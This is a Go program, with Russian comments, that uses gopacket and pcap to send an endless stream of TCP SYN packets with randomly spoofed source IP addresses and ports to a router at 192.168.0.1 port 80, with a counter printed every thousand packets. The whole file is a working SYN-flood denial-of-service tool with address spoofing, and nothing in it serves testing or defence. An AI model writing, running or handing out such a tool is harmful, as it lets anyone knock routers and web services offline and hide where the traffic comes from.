package main

import (
	"fmt"
	"math/rand"
	"net"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
	"github.com/google/gopacket/pcap"
)

func main() {
	targetIP := "192.168.0.1"
	targetPort := 80
	iface := "wlp1s0"

	// MAC роутера (из ip neigh)
	dstMAC, err := net.ParseMAC("02:10:18:4e:e6:dc")
	if err != nil {
		panic(err)
	}
	// MAC твоей wlan0 (из ip link show wlan0) — подставь свой
	srcMAC, err := net.ParseMAC("e4:a4:71:45:66:bd")
	if err != nil {
		panic(err)
	}

	handle, err := pcap.OpenLive(iface, 65535, true, pcap.BlockForever)
	if err != nil {
		panic(err)
	}
	defer handle.Close()

	var count uint64
	for {
		eth := &layers.Ethernet{
			SrcMAC:       srcMAC,
			DstMAC:       dstMAC,
			EthernetType: layers.EthernetTypeIPv4,
		}

		ip := &layers.IPv4{
			Version:  4,
			TTL:      64,
			SrcIP:    randomIP(),
			DstIP:    net.ParseIP(targetIP).To4(),
			Protocol: layers.IPProtocolTCP,
			IHL:      5,
		}

		tcp := &layers.TCP{
			SrcPort: layers.TCPPort(rand.Intn(65535)),
			DstPort: layers.TCPPort(targetPort),
			SYN:     true,
			Seq:     rand.Uint32(),
			Window:  1024,
		}
		tcp.SetNetworkLayerForChecksum(ip)

		buf := gopacket.NewSerializeBuffer()
		opts := gopacket.SerializeOptions{
			ComputeChecksums: true,
			FixLengths:       true,
		}
		if err := gopacket.SerializeLayers(buf, opts, eth, ip, tcp); err != nil {
			panic(err)
		}

		if err := handle.WritePacketData(buf.Bytes()); err != nil {
			fmt.Println("send error:", err)
		}

		count++
		if count%1000 == 0 {
			fmt.Printf("отправлено пакетов: %d\n", count)
		}
	}
}

func randomIP() net.IP {
	return net.IPv4(
		byte(rand.Intn(255)), byte(rand.Intn(255)),
		byte(rand.Intn(255)), byte(rand.Intn(255)),
	).To4()
}